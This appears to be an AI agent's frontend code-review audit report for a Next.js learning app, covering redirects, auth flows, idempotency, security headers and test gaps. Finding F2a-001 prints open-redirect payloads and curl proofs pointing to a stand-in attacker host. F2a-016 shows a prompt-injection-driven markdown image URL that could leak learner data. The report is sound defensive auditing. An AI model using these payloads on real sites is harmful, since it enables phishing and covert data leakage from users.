# F2a — App shell, routing, auth, API client (frontend code review)

## 1. Header

- **Stage:** F2a (frontend code, slice a) · **Agent:** frontend code reviewer · **Model:** Sonnet 5.5, medium effort
- **Baseline:** `audit-baseline-2026-11-21` = `c56dc680c3c238d948894a63bb2b21cc09182bcb` (working tree for `frontend/` identical to the tag; only `docs/audit/` is untracked/modified)
- **Date:** 2026-11-23 · **Mode:** read-only, no Docker, no browser, no stack. Tooling ran in a temp copy under the scratchpad (nothing written into the repo except this report and `docs/audit/2026-11-21/F2a/redirect-proof.ts`).
- **Live tokens / spend:** none.

## 2. Summary

The slice is tidy: strict TypeScript, zero `any`, zero eslint findings, 251 unit tests green, the proxy, route guard, API client and auth screens are small single-purpose classes with good test headers. The one serious defect is an open redirect: `RedirectPolicy.safeNext` accepts `/.//host`, which `proxy.ts` turns into a 307 to another site (reproduced against a real `next start`). Next in importance: Reset-password "Send a new code" cannot work when the sign-up check is on; credit-spending creates never send an `Idempotency-Key` although the brief says they do; an expired session is never handled globally; `PlainText` turns `\frac{1}{2}` into "12" in PDFs; and there are no security headers or no-store defaults at the Next layer. 968 lines of API types are hand-written with an unchecked `as T` at the client boundary (list for X1 in section 6).

| Severity | Count |
|---|---|
| Critical | 0 |
| High | 1 |
| Medium | 6 |
| Low | 12 |
| Info | 4 |

### Tooling results

| Check | Result |
|---|---|
| `tsc --noEmit` (temp copy, after `next typegen`) | **0 errors**. `strict: true` is on (`tsconfig.json`). `incremental` writes `tsconfig.tsbuildinfo` (the file exists in the working dir and is git-ignored), so I ran in a copy. |
| ESLint (`eslint .`, next core-web-vitals + typescript) | **0 errors, 0 warnings** over all of `frontend/`. 8 `eslint-disable react-hooks/exhaustive-deps` lines exist outside this slice (use-lesson, test-tab-panel, topic-step, quick-check, quiz-taker, use-quote, code-editor, runs-view, use-loaded): listed for F2b/c/d/f. |
| `bun test` on the 21 test files of this slice | **251 pass, 0 fail**, 455 expects. |
| `next build` | Default Turbopack build could not run in the copy (it rejects a symlinked `node_modules`; a full 805 MB copy into RAM-backed `/tmp` was not worth it on this machine). **`next build --webpack` passed**: 37 pages generated, `proxy` recognised, no warnings. Dynamic (`ƒ`): `/`, `/auth*`, `/api/*`, `/contact`, `/privacy`, `/terms`, `/onboarding`, `/lessons/[id]`, `/quizzes/[id]`, console learner pages. Static (`○`): the client-fetched app pages (`/lessons`, `/wallet`, `/buy`, ...), so no personalised data is baked into a static page. 25 "Retrying 1/3" lines during compile = `next/font/google` could not reach Google Fonts from this sandbox and fell back silently (the build still exits 0; a build with no network gets fallback fonts, see F2a-020). Next 16 prints no route-size table; from the webpack manifests, gzip: shared main+framework+polyfills **168 KB**, `/auth` first load about **284 KB**, `/wallet` 280, `/lessons/new` 303, `/lessons/[id]` 435, console routes 420-450 (approximation, summed entry chunks; F1 owns performance and should re-measure with Turbopack). `react-pdf` (269 KB gz chunk) and recharts (106 KB) are not in any initial route chunk. |
| knip | **Not run.** `npx --yes knip` was refused by the permission classifier (running a freshly downloaded package). Manual substitute: every file of this slice has at least one importer (lowest is `client-address`, `route-guard`, `sign-in-providers`, `site-header`, each used once, correctly); every dependency in `package.json` is imported somewhere (`katex` and `shadcn` are used through CSS `@import`s only; `react-dom` implicitly). No dead file or export found in the slice by hand. |

## 3. Findings

### F2a-001 — Open redirect: `RedirectPolicy.safeNext("/.//evil.example")` returns `//evil.example`, and the route guard redirects to it
- Severity: High
- Confidence: Confirmed (reproduced against a real `next start` of the baseline)
- Category: security
- Where: `frontend/lib/safe-redirect.ts:368-377` (`RedirectPolicy.safeNext`); used by `frontend/lib/route-guard.ts:324` (`RouteGuard.redirectFor`, which `frontend/proxy.ts:14` turns into `NextResponse.redirect`), and by every auth page (`app/auth/page.tsx:19`, `verify`, `forgot`, `reset`, `finish`) and `app/onboarding/page.tsx:8`, which hand the value to `router.push` / `router.push(next)` after sign-in, verify, reset, finish and "I'll do this later".
- Evidence:
```
$ bun run docs/audit/2026-11-21/F2a/redirect-proof.ts
RouteGuard target: //evil.example
proxy.ts redirect URL: http://evil.example/
$ curl -si -H "Cookie: lc_session=1; lc_onboarded=1" "http://127.0.0.1:7398/auth?next=/.//evil.example"
HTTP/1.1 307 Temporary Redirect
location: http://evil.example/
$ curl ... /auth/verify?next=/.//evil.example      -> location: http://evil.example/
```
  Cause: the check resolves the value against a placeholder origin and compares origins, but then returns `url.pathname + search + hash`. The WHATWG parser removes the dot segment, so `/.//evil.example`, `/..//evil.example`, `/a/..//evil.example`, `/%2e//evil.example` and `/./\evil.example` stay on the placeholder origin and come out as the protocol-relative `//evil.example`. The existing test list (`safe-redirect.test.ts`) covers `//x`, `/\x`, tab and encoded slashes, but not dot segments; its "never leaves the site" assertion (`!startsWith("//")`) is only run on `%2F` variants.
- Impact: a phishing link on the real domain, `https://socra/auth?next=/.//attacker.example`, redirects a signed-in visitor straight to the attacker with no click (proxy 307), and a signed-out visitor after they type their password (`router.push("//attacker.example")` does a hard navigation off-site). Attacker page can be a look-alike "session expired, sign in again" form. Needs only a crafted link.
- Recommended fix: in `RedirectPolicy.safeNext`, after the origin check, reject (return the fallback) any result that starts with `//` or `/\`, or better return only a result where `result[1]` is not `/` or `\`; also reject values containing `\`, tab, CR or LF outright. Add tests to `lib/safe-redirect.test.ts` for the five values above (fail-without: they currently return `//evil.example`) and a `RouteGuard.redirectFor("/auth", "?next=%2F.%2F%2Fevil.example", {signedIn:true,onboarded:true})` case in `route-guard.test.ts` asserting the target starts with a single `/`. As defence in depth, `proxy.ts` can check `new URL(target, request.url).origin === request.nextUrl.origin` before redirecting. Also re-check the backend OAuth `start?next=` handling (B1d/B2d).
- Fix size: S
- Related: F3 (frontend security); `00-product-brief.md` journey 3 (`next`); `safe-redirect.test.ts` header ("an open redirect after sign-in lets a phishing link bounce a freshly signed-in user").

### F2a-002 — "Send a new code" on the reset-password screen never works when the sign-up check (Turnstile) is on
- Severity: Medium
- Confidence: Likely (clear from code; backend `ForgotPasswordView` calls `CaptchaGate().check` at `backend/accounts/views.py:258`)
- Category: correctness
- Where: `frontend/app/auth/reset/reset-form.tsx:80-93` (`resend` calls `new AuthApi().forgot(email)` with no token) and the screen has no `CaptchaWidget`; compare `forgot-form.tsx` and `verify-form.tsx`, which draw one.
- Evidence: `await new AuthApi().forgot(email);` with `captchaToken` defaulting to `null`, so `CaptchaRules.withToken` sends no `captcha_token`; the API answers `400 captcha_failed` for every address while the switch is on, and the screen shows "Please complete the security check", with nothing to complete.
- Impact: a learner whose first code never arrived (spam folder, typo) has no way to get a second one from this screen; only "Use a different email" (back to the forgot form) works. The switch is a console option, off by default, but the launch checklist says it may be turned on.
- Recommended fix: add `useCaptchaConfig` + `CaptchaWidget` to `reset-form.tsx` exactly as in `verify-form.tsx`, pass the token to `forgot`, reset it after each try; add an e2e or component-level test (the existing `signin.spec.ts` reset case runs with the check off).
- Fix size: S
- Related: F2a-013, B1d accounts.

### F2a-003 — Credit-spending creates are sent without an `Idempotency-Key`; the brief says they carry one
- Severity: Medium
- Confidence: Likely
- Category: correctness
- Where: `frontend/lib/lessons-api.ts:60-70` (`create`), `:75` (follow-up), `:113` (materials), `:145` (start attempt), `frontend/lib/quizzes-api.ts:27, :56`, `lib/credits/credits-api.ts:39` (streak repair); only `lib/payments/payments-api.ts:15` sends the header. Backend accepts it as optional on `POST /lessons`, `/lessons/{id}/followups`, `/materials`, `/test/attempts`, `POST /quick-quizzes` (`backend/lessons/idempotency.py`, `backend/quizzes/views.py:149`).
- Evidence: `grep -rn Idempotency frontend/lib frontend/components` finds the header only in `payments-api.ts` and `use-buy.ts`. `00-product-brief.md` line 79 says `POST /api/lessons ... with Idempotency-Key`.
- Impact: the busy flag stops a double click, but not a retry after a lost response: on a flaky mobile connection the learner sees "We couldn't reach Socra", presses again, and a second lesson (and a second charge, 3 to 10 credits) is made. Spec ST-01 says a "reload/double-click never charges twice"; the frontend half of that is missing.
- Recommended fix: `ApiClient`/`LessonsApi` create a key per user intent (generate in the form on first submit, keep it in a ref until success or a deliberate edit, as `use-buy.ts` does) and pass `headers: {"Idempotency-Key": key}` on every spending POST. Tests: `lessons-api.test.ts` asserts the header; a retry reuses it.
- Fix size: M
- Related: ST-01, RL-03, B1g lessons, B1h quizzes, X2 money flow.

### F2a-004 — A session that ends while the app is open is never handled: the UI keeps showing the learner as signed in and each screen invents its own error
- Severity: Medium
- Confidence: Likely
- Category: correctness / ux
- Where: `frontend/lib/api.ts:68-80` (after a failed refresh the 401 is simply thrown), `components/auth-provider.tsx` (user is read once at mount), `components/credits/credits-provider.tsx:84` (the only `observe` listener: 402 only). `RefreshView` clears the marker cookies and answers `session_expired` (`backend/accounts/cookies.py`, `views.py:520-545`), but nothing reads that code in the frontend (`grep session_expired` finds nothing).
- Impact: after 7 days, a logout from another device, or a password reset elsewhere, the header still shows the name and menu; the lessons list says "We couldn't load your lessons", quiz pages "We couldn't load this quiz", the balance chip silently freezes. The next client navigation does get redirected by `proxy.ts` (the markers were cleared), but a learner mid-test who presses Save sees only a generic failure and can lose typed answers.
- Recommended fix: in `AuthProvider`, `apiClient.observe` a 401 with code `session_expired` (or any 401 after the refresh step) and set `user = null`, toast "Please sign in again" and `router.replace('/auth?next=' + current path)`; add a test beside `api.test.ts` (listener receives the 401 after a failed refresh) and an e2e (clear cookies, press an action).
- Fix size: S
- Related: AU-10; F2a-008.

### F2a-005 — `PlainText.of` damages LaTeX: `\frac{1}{2}` becomes "12", `$5 and $10` loses its dollars
- Severity: Medium
- Confidence: Confirmed
- Category: correctness
- Where: `frontend/lib/plain-text.ts:314-336`, used for the lesson and study-sheet PDFs (`lib/pdf/lesson-pdf.tsx:19`, `lib/pdf/study-pdf.tsx:22`, F2f).
- Evidence: `bun -e 'PlainText.of("Half is $\\frac{1}{2}$ and $x^2$; costs $5 and $10")'` prints `Half is 12 and x^2; costs 5 and 10`. The table maps `frac` to `""` and then strips every `{` and `}`, so numerator and denominator run together. `\sqrt{x}` gives "√x" (fine), `\text{...}`, `\left(`, `\mathbf`, `\sum_{i}^{n}` keep their command words.
- Impact: a printed study sheet for fractions, probability or physics shows wrong maths (`1/2` reads as twelve), in a product whose point is teaching it. The existing test file does not cover `frac`.
- Recommended fix: parse `\frac{a}{b}` into `(a)/(b)` (and `\dfrac`, `\tfrac`, `\binom`) before brace stripping; handle `\text{}`; only treat `$…$` as maths when it looks like it (no space after the opening `$`). Or render PDF maths properly. Tests in `plain-text.test.ts` for each case.
- Fix size: S
- Related: F2f (PDF), F3 rich content.

### F2a-006 — No security headers and no cache defence at the Next layer
- Severity: Medium
- Confidence: Likely (config read; response headers not observed because the audit stack is not mine to run)
- Category: security / deploy
- Where: `frontend/next.config.ts:15` (`const nextConfig: NextConfig = {}`); `frontend/app/api/[...path]/route.ts:58-60` (response headers copied unchanged); `proxy.ts` adds none.
- Evidence: no `headers()`, no CSP, `frame-ancestors`/`X-Frame-Options`, `Referrer-Policy`, `X-Content-Type-Options`, `Permissions-Policy`; `poweredByHeader` left on. Django sets `Cache-Control` on only a few responses (`console/views/base.py` no-store; marketing public; media private), so authenticated GETs such as `/api/auth/me`, `/api/credits/balance`, `/api/profile`, `/api/lessons` leave with no cache directive and the proxy does not add one.
- Impact: the credit-purchase and sign-in pages can be framed (clickjacking) by any site; the Turnstile script and the sandbox rely on CSP the app never sets for its own pages. If a CDN or reverse proxy in front is ever told to cache 200 GETs (the launch checklist puts one in front of Next), one learner's `/api/auth/me` or balance can be cached and served to another, since the cookie is not part of a default cache key. Today nothing is wrong by default; it is one proxy setting away.
- Recommended fix: add `headers()` in `next.config.ts` (frame-ancestors 'none' or `X-Frame-Options: DENY`, `Referrer-Policy: strict-origin-when-cross-origin`, `X-Content-Type-Options: nosniff`, `Permissions-Policy`, and a CSP after F3 decides the sandbox and Turnstile origins), `poweredByHeader: false`; in the proxy route set `Cache-Control: private, no-store` and `Vary: Cookie` on every upstream response that has no `Cache-Control` of its own (public marketing endpoints keep theirs). Test: a unit test of a small `ProxyHeaders` class and one e2e header assertion.
- Fix size: S
- Related: F3, X3 deploy; product brief section 7 (launch checklist).

### F2a-007 — Typed API responses are hand-written and unchecked
- Severity: Medium
- Confidence: Likely
- Category: design / test-gap
- Where: `frontend/lib/types.ts` (968 lines, header "Mirrors the API"), `lib/api.ts:77` (`(await response.json()) as T`), every `*-api.ts` (`return this.client.request(...)` takes its type from the declared return type); also `lib/lessons-api.ts`, `lib/quizzes-api.ts`, `lib/credits/types.ts`, `lib/payments/*`, `lib/console-api.ts`.
- Evidence: CI already validates the OpenAPI schema (`manage.py spectacular --validate --fail-on-warn`, `Makefile:73`, `.github/workflows/ci.yml:46`), but nothing consumes it: no `openapi-typescript`, no contract test. Only `SignInProviders.clean`, `CaptchaRules.parse`, `PublicLanding.isPricing` validate at runtime; the other roughly 150 endpoints trust the shape.
- Impact: a renamed or retyped field on the backend (it has happened elsewhere in this project, see `title_en`/`source` open work) compiles, passes bun tests, and fails only in the browser as `undefined`. `Stage`, `Band`, `QuestionType`, `RunStatus`, `NodeStatus` etc. are string unions kept in two places.
- Recommended fix: generate types from the schema in CI (`spectacular --file` then `openapi-typescript`, check the generated file in or diff it in CI) and make `types.ts` re-export from it; or a contract test in `tests/` that loads each hand-written type's endpoint sample. See the list in section 6 for X1.
- Fix size: L
- Related: X1 (API contract), all F2 slices.

### F2a-008 — `AuthProvider` treats any non-401 failure of `/auth/me` as "signed out"
- Severity: Low
- Confidence: Likely
- Category: correctness
- Where: `frontend/components/auth-provider.tsx:29-56` (`fetchMe` rethrows non-401, the effect does `.catch(() => null)`).
- Evidence: a 500, 502 (proxy `bad_gateway`) or network error sets `user = null`, `loading = false`, and there is no retry.
- Impact: during a short backend blip the header flips to "Sign in / Get started" for a signed-in learner and `firstName`, `ConsoleGate`, `BalanceChip`, `CreditsProvider` all behave as signed out until a full reload (the `lc_session` marker means the guard still lets pages through).
- Recommended fix: keep a third state (`error`) and retry with back-off; do not clear `user` on non-401; test with a fake `apiClient`.
- Fix size: S

### F2a-009 — "My lessons": out-of-order responses and "Show more" can show the wrong list
- Severity: Low
- Confidence: Likely
- Category: correctness
- Where: `frontend/app/lessons/page.tsx:64-78` (`load` and the debounced effect), `:193` (the "Show more" button).
- Evidence: each `load` call writes `setLessons`/`setNext` when it resolves, with no cancellation or request id. The effect cleanup clears only the timer, not an in-flight request.
- Impact: typing "ab" after "a" and the "a" reply arriving last shows results for "a" under a box that says "ab"; pressing "Show more lessons" and then a filter chip appends the old filter's next page to the new list. Workaround: retype. `quizzes/page.tsx` and `wallet/history` have the same shape but no filters, so only "Show more" double-click.
- Recommended fix: keep an incrementing `request` ref in `load`, ignore stale resolutions (or `AbortController` through `ApiClient`); disable "Show more" while loading. Test via a small `ListLoader` class (the repo's pattern) with a fake API.
- Fix size: S

### F2a-010 — Landing page forwards the *first* `X-Forwarded-For` entry, which the client chooses
- Severity: Low
- Confidence: Likely
- Category: security
- Where: `frontend/app/page.tsx:83` (`...get("x-forwarded-for")?.split(",")[0]`), passed to `PublicLanding` (`lib/landing/public-landing.ts:73`) as the address Django limits by.
- Evidence: the proxy route was fixed to use `ClientAddress.of(header, hops)` (the last entry, or the Nth from the right) with a test; the landing page still takes entry 0 and ignores `EDGE_PROXY_HOPS`.
- Impact: a visitor can pick the address their limit bucket is counted under for `/api/public/testimonials` and `/pricing`. Low: both are cheap and cached for 60 s by the API. Also, the page is dynamic and makes two backend calls on every load, with a 2.5 s timeout each, so a slow backend delays the front page by up to 2.5 s (by design, see the comment on `page.tsx`).
- Recommended fix: use `ClientAddress.of(header, ClientAddress.hops(process.env.EDGE_PROXY_HOPS))` here too, with a test.
- Fix size: S
- Related: `client-address.ts` header; core.E002.

### F2a-011 — Logout leaves per-user data in the browser, and none of it is keyed by user
- Severity: Low
- Confidence: Likely
- Category: privacy
- Where: `frontend/components/auth-provider.tsx:93-98` (`logout`); stores: `socra.onboarding` (answers and up to 2,000 characters of free-text notes, `lib/onboarding-flow.ts:174`), `socra.pendingEmail`, `socra.pendingTopic`, `deck:*` (sessionStorage, `lib/deck-session.ts`), `lesson-book:read:<id>` and `socra.notices.dismissed` (localStorage).
- Impact: on a shared school computer, learner B who signs up in the same tab resumes learner A's half-finished onboarding answers and notes (`OnboardingView` prefers the stored place over the new profile); B's address field in the verify screen can show A's email. Small data, same tab only for session storage; localStorage items hold only ids and flags.
- Recommended fix: a `ClientState` class that removes all `socra.*`, `deck:*`, `lesson-book:*` keys; call it from `logout` and from a `login`/`verify`/`finish` success when the user id differs from the stored one. Test with fake storages.
- Fix size: S

### F2a-012 — Reset-password and verify screens: a few client-state edges
- Severity: Low
- Confidence: Likely
- Category: ux
- Where: `app/auth/verify/verify-form.tsx:99-116`, `reset-form.tsx:80-93`, `components/code-boxes.tsx:229`, `app/auth/finish/finish-form.tsx:265`.
- Evidence and impact (grouped, each small):
  1. `resend` starts the 60 s cooldown before the request, so a network failure (not a 429) locks the button for a minute though nothing was sent.
  2. `CodeBoxes` input has `maxLength={14}`; pasting a whole line such as "Your code is 123456" is cut to 14 characters before `CodeEntry.digits` runs, so the code is lost (the documented "123 456" paste works).
  3. `finish-form` shows "That took too long" for any failure of `GET /auth/oauth/finish`, including a transient network error; "Back to sign in" then restarts the whole Google round trip.
  4. `PendingEmail` is one key shared by sign-up verify and password reset, so starting one flow overwrites the other's address.
- Recommended fix: start the clock after a successful or 429 answer; drop `maxLength` and slice in `onChange`; map only `finish_expired`/404 to "expired"; give each flow its own key. Add tests to the matching `lib/*.test.ts`.
- Fix size: S

### F2a-013 — `ApiClient` leaks raw `TypeError`/`SyntaxError` for network and malformed-body cases
- Severity: Low
- Confidence: Likely
- Category: correctness / test-gap
- Where: `frontend/lib/api.ts:44-80, 91-96, 20-23`.
- Evidence: `fetcher` rejection propagates as a bare `TypeError` (not `ApiError`); `refreshSession` has `try/finally` with no `catch`, so a dropped connection during the refresh rejects the original request instead of returning its 401; `response.json()` on a 2xx with an empty or non-JSON body (not 204) throws `SyntaxError`; `documentCookie` calls `decodeURIComponent` which throws `URIError` on a malformed `csrftoken`, failing every unsafe request; `detail` of a non-string type becomes `message`. `api.test.ts` has no case for any of these.
- Impact: most callers map "not an ApiError" to "We couldn't reach Socra" (`AuthErrors.message`), which mislabels a bad 200 body; callers that only check `instanceof ApiError` show nothing. Small in practice.
- Recommended fix: wrap fetch failures in `ApiError(0, "network_error", ...)`, catch in `refreshSession` and return false, guard `json()` and `decodeURIComponent`, coerce `detail` to a string; add the five tests.
- Fix size: S

### F2a-014 — Accessibility details in the shell and auth screens
- Severity: Low
- Confidence: Likely
- Category: a11y
- Where: `app/auth/auth-form.tsx:105-125` (role `tablist` with plain buttons: no roving tabindex or arrow keys, and the "tabpanel" contains the whole form); `components/site-header.tsx:260-282` (account-menu items navigate with `onClick router.push`, so they are not links: no middle-click or "open in new tab", and no URL announced); `app/onboarding/onboarding-view.tsx:261` (`role="progressbar"` on an `<ol>` replaces its list semantics and the `li` children are unnamed); `auth-form.tsx:207` (`CheckIcon aria-label="done"` but the unmet state has no text).
- Impact: keyboard and screen-reader users get a tab control that does not behave as one. Not blocking.
- Recommended fix: make the mode switch two links (they already change the URL) or implement the tab pattern; use `DropdownMenuItem render={<Link/>}` (base-ui) for navigation items; put the progressbar role on a `div` with `aria-valuetext="Step 2 of 5"`.
- Fix size: S
- Related: F1 (a11y).

### F2a-015 — Hindi: `<html lang="en">`, Latin-only fonts, and `Markdown` has no `lang`
- Severity: Low
- Confidence: Likely
- Category: a11y / ux
- Where: `app/layout.tsx:38` (fixed `lang="en"`), `:11-29` (`subsets: ["latin"]` for Fredoka, Nunito, JetBrains Mono: none has Devanagari), `components/markdown.tsx:11` (no `lang` prop, so study-sheet and quiz text written in Hindi is read by screen readers as English).
- Impact: Hindi text falls back to whichever system font the device has (headings in Fredoka look inconsistent), and is mispronounced by assistive tech. Hindi is a stated learner language (brief section 5, T6).
- Recommended fix: add `Noto_Sans_Devanagari` (subset `devanagari`) to the font stack; pass the lesson's `preferred_language` as `lang` on `Markdown` containers (one prop, default undefined). Tests: unit test of a `LanguageAttr` helper.
- Fix size: S
- Related: F1, F2b/F2c (where lesson text is drawn).

### F2a-016 — Markdown from the model may load remote images
- Severity: Low
- Confidence: Suspected (react-markdown defaults; not exercised with a real model output)
- Category: security / privacy
- Where: `frontend/components/markdown.tsx:21-26` (`ReactMarkdown` with only `remarkMath`, `rehypeKatex`).
- Evidence: no `components`/`urlTransform`/`allowedElements`: raw HTML is off (good, the comment is right) and `javascript:` URLs are sanitised, but `![x](https://attacker/x.png?q=...)` renders an `<img>` that the browser fetches. KaTeX `trust` is off by default (good); `throwOnError` is off.
- Impact: a prompt-injected topic or a hallucinating model can cause a learner's browser to request an external URL (tracks IP, user-agent, referrer; the learner's own text could be put in the query). The brief says this audit's F3 covers rich content; flagging it for them.
- Recommended fix: `allowedElements`/`disallowedElements: ["img"]` (or a `components.img` that renders nothing unless the URL is a same-origin media URL), and `a` with `rel="noopener noreferrer" target="_blank"`. Test: `markdown.test.tsx` asserting no `<img>` for an external URL.
- Fix size: S
- Related: F3.

### F2a-017 — Duplicated literals that must change together
- Severity: Low
- Confidence: Likely
- Category: code-quality
- Where: cookie names `lc_session`/`lc_onboarded` are literals in `proxy.ts:11-12`, `lib/session-probe.ts:416`, `lib/landing-content.ts` (`SESSION_COOKIE`) and the backend `AuthCookies`; the protected-route list is in both `RouteGuard.PROTECTED` and `proxy.ts` `config.matcher`; `NO_REFRESH_PATHS` in `api.ts` is a second list of auth endpoints; `/console` is handled outside `PROTECTED`.
- Impact: adding a protected area to one place and not the other leaves it unguarded for the page-level redirect (the API still authorises). Also `proxy.ts` runs for `/` and does nothing there.
- Recommended fix: one `SessionCookies` constants class used by proxy, probe and landing; build the matcher from `RouteGuard.PROTECTED` in a test that asserts every protected prefix is matched (the matcher must be a static literal, so assert it instead of generating it).
- Fix size: S

### F2a-018 — Small hygiene items
- Severity: Low
- Confidence: Likely
- Category: code-quality
- Where and what:
  - `app/onboarding/onboarding-view.tsx:180,191,192` use `value as never` (three casts) and `auth-form.tsx:139` `as unknown as HTMLInputElement`; `:87` `profile as Profile`.
  - `app/profile/page.tsx:57` `CONTACT_TOPICS.find(...)!` crashes the page if the topic id is renamed.
  - `app/error.tsx` and `not-found.tsx` link to "Back to my lessons" for signed-out visitors, who are then sent to sign in.
  - `ConfirmDialog` closes even when `onConfirm` throws and re-throws into an unhandled rejection (`components/confirm-dialog.tsx:91-99`); callers today catch their own errors.
  - `shadcn` (a CLI with an MCP SDK, Babel, ts-morph) is in `dependencies` only for `@import "shadcn/tailwind.css"`; move to `devDependencies` or vendor the CSS.
  - `package.json` has a non-standard `ignoreScripts` key (ignored by bun).
  - `console.error(error)` in `error.tsx`/`global-error.tsx` is the only client error reporting; nothing is sent anywhere (fine for now).
  - Credits balance of the previous user is held in `CreditsProvider` state until the next fetch after a user switch (`balance: signedIn ? balance : null` hides it only while signed out).
- Fix size: S

### F2a-019 — No unit tests for the proxy route handler, `proxy.ts`, `AuthProvider` or the auth screens
- Severity: Low
- Confidence: Confirmed
- Category: test-gap
- Where: `frontend/app/api/[...path]/route.ts` (header stripping, 502 `bad_gateway`, SSE pass-through, `encodeURIComponent` of path segments), `frontend/proxy.ts` (cookie reading, redirect), `components/auth-provider.tsx`, `app/auth/*`.
- Evidence: only `ClientAddress`, `RouteGuard`, `SessionProbe` are tested; behaviour is covered by e2e (`signin.spec.ts`, `onboarding-refresh.spec.ts`), and `e2e/spec-map.json` maps every route folder of this slice to a spec (`frontend/app/auth/**`, `app/api/**`, the shell files, `app/{buy,wallet,streak}/**`, `{privacy,terms,contact}`). The open redirect (F2a-001) slipped through for this reason. I checked by hand that `%2e%2e` path segments cannot escape `/api` (Next normalises them: `/api/%2e%2e/admin/login` is a 404, `/api/..%2fadmin/x` reaches Django as `/api/..%2Fadmin/x`).
- Recommended fix: extract the forward logic into a `ProxyRequest` class (headers in, headers out) and test it with a fake fetch; add the redirect assertion in F2a-001.
- Fix size: M

### F2a-020 — Info notes
- **Info (decision to revisit): the frontend Dockerfile is a dev image** (`bun run dev`); there is no production image or `next start` path in the repo. Deployment is out of scope per the roadmap; flag for X3.
- **Info: `next build` needs Google Fonts at build time** (`next/font/google` for three families). With no network the build here still exited 0 but with fallback fonts and 25 retry lines; a CI or Docker build with no egress would ship system fonts unnoticed. Consider `next/font/local`.
- **Info: `app/error.tsx` uses the `retry` prop** which is correct for Next 16.3 (`unstable_retry` became `retry` in 16.3.0, per `node_modules/next/dist/docs/.../error.md`), not a bug.
- **Info: stale-marker trap is closed**: if `lc_session` outlives the tokens, the first failed refresh makes `RefreshView` clear the markers (`AuthCookies().clear`), so `/auth` is reachable again (checked because `RouteGuard` sends signed-in visitors away from `/auth`).

## 4. What's good (a fix must not break)

- `ApiClient`: one client for the whole app, CSRF on unsafe methods, one shared silent refresh (`refreshing ??=`), refresh skipped for auth paths, `Retry-After` and `extra` kept on `ApiError`, error observers that cannot break a request. `ApiError.code` is the contract the screens switch on.
- Proxy route handler: buffers bodies (documented uvicorn reason), streams responses so SSE works, `redirect: "manual"`, `cache: "no-store"`, keeps multiple `Set-Cookie`, strips hop-by-hop headers, passes `request.signal`, trusts only the Nth-from-right `X-Forwarded-For` (`ClientAddress`), 502 JSON on upstream failure, path segments re-encoded and `..` cannot climb out (checked).
- `SessionProbe` avoids the red 401 on public pages without a failed refresh; `RouteGuard` is a pure class with a table-style test; markers carry no authority and are documented as such.
- Auth screens: server remains the authority, field errors map onto inputs, error copy never names status codes, enumeration-safe sentences (`INVALID_CODE`, forgot screen), `useSyncExternalStore` for sessionStorage reads (no hydration mismatch), double-submit guards (`submitting`, `checking`, `saving`), captcha token reset after every try, `prefers-reduced-motion` respected in onboarding.
- Effects clean up: every `useEffect` in the slice that starts a request has an `active` flag; every interval and listener (`verify`, `reset`, `credits-provider`) is cleared.
- No `any`, no `@ts-ignore`, no hard-coded "Lesson Crafter" in anything visible, route-level `loading.tsx` for lessons, quizzes and the root, `not-found.tsx`, `error.tsx`, `global-error.tsx` with its own `<html>`.
- Dynamic/static split is right: pages that read `cookies()`/`searchParams` are dynamic; no personalised data is rendered statically.

## 5. Coverage ledger

| Unit | Status |
|---|---|
| `app/api/[...path]/route.ts`, `app/api/session/route.ts` | reviewed (plus a local run against an echo upstream: header and path behaviour) |
| `proxy.ts`, `next.config.ts`, `package.json`, `eslint.config.mjs`, `tsconfig.json`, `Dockerfile` | reviewed |
| `app/layout.tsx`, `page.tsx`, `error.tsx`, `global-error.tsx`, `not-found.tsx`, `loading.tsx`, `landing.css`, `icon.svg`, `apple-icon.png` | reviewed (`globals.css` 245 lines: only the token mapping and font variables checked, F1 owns design) |
| `app/auth/*` (page, auth-form, brand-panel, verify, forgot, reset, finish) | reviewed |
| `app/onboarding/*`, `app/buy/*`, `app/lessons/*` (list, `[id]`, `new`, loading, layouts), `app/quizzes/*` (list, `[id]`, new, loading), `app/profile/*`, `app/wallet/*`, `app/streak/*`, `app/contact`, `app/privacy`, `app/terms` | reviewed (page shells only; the components they mount belong to F2b/c/f) |
| `components/auth-provider`, `site-header`, `captcha-widget`, `code-boxes`, `confirm-dialog`, `form-field`, `provider-buttons`, `status-card`, `theme-toggle`, `markdown`, `brand/logo`, `use-captcha-config`, `use-profile-options`, `use-profile` | reviewed |
| `lib/api`, `auth-api`, `auth-errors`, `auth-form`, `route-guard`, `safe-redirect`, `setup-marker`, `session-probe`, `client-address`, `sign-in-providers`, `captcha`, `pending-email`, `pending-topic`, `resend-clock`, `code-entry`, `browser-timezone`, `utils`, `format`, `initials`, `mailto`, `clipboard`, `plain-text` | reviewed |
| their 21 `*.test.ts` files | run (251 pass); `api`, `route-guard`, `safe-redirect` test bodies read, the others by header and case list only (partial) |
| `lib/types.ts` (968 lines) | partial: read lines 1-330 fully (user, profile, lessons, quizzes basics, sheets, run events); lines 330-968 (attempts, quick quizzes, whole console section) listed by type name with their endpoints and not compared to the backend serializers |
| `app/console/**` | not in this slice (F2d) |
| knip | not run (see Tooling) |
| Turbopack production build | not run (symlink limitation); webpack build run instead |

## 6. Hand-written API types and their endpoints (for X1)

All in `frontend/lib/types.ts` unless noted; none are generated and none are checked at runtime (`ApiClient.request<T>` casts).

| Type(s) | Endpoint(s) |
|---|---|
| `User` (+ `is_staff`, `profile_complete`) | `POST /auth/login`, `/auth/verify`, `/auth/password/reset`, `/auth/oauth/finish`, `POST /auth/refresh`, `GET /auth/me` |
| `CaptchaConfig` (`lib/captcha.ts`) | `GET /auth/captcha` |
| `SignInProvider` (`lib/sign-in-providers.ts`) | `GET /auth/providers` |
| `{email,name}` finish info (`lib/auth-api.ts`) | `GET /auth/oauth/finish` |
| `FieldErrors`, `ApiError` shape (`detail`, `code`, `fields`, extras, `Retry-After`) | every endpoint's error body (DRF exception handler) |
| `Profile`, `ProfileInput`, option lists (`Record<string, ApiChoice[]>`, `lib/onboarding-flow.ts`) | `GET/PUT /profile`, `GET /profile/options` |
| `PublicTestimonial`, `PublicPricing` (`lib/landing/types.ts`, validated by `PublicLanding.isPricing`) | `GET /public/testimonials`, `/public/pricing` |
| `LessonSummary`, `LessonDetail`, `Page<T>`, `Stage`, `Route`, `Entry`, `Intent`, `Origin`, `LevelSource`, `Assessment`, `QuizResultSummary`, `FollowupOffer` | `GET/POST /lessons`, `GET/DELETE /lessons/{id}`, `POST /lessons/{id}/retry`, `/followups`, `/choice` |
| `QuizForLearner`, `QuizReview`, `LearnerQuestion`, `ReviewQuestion`, `Answer` | `GET /lessons/{id}/quizzes/{kind}`, `POST .../attempt`, `GET .../review` |
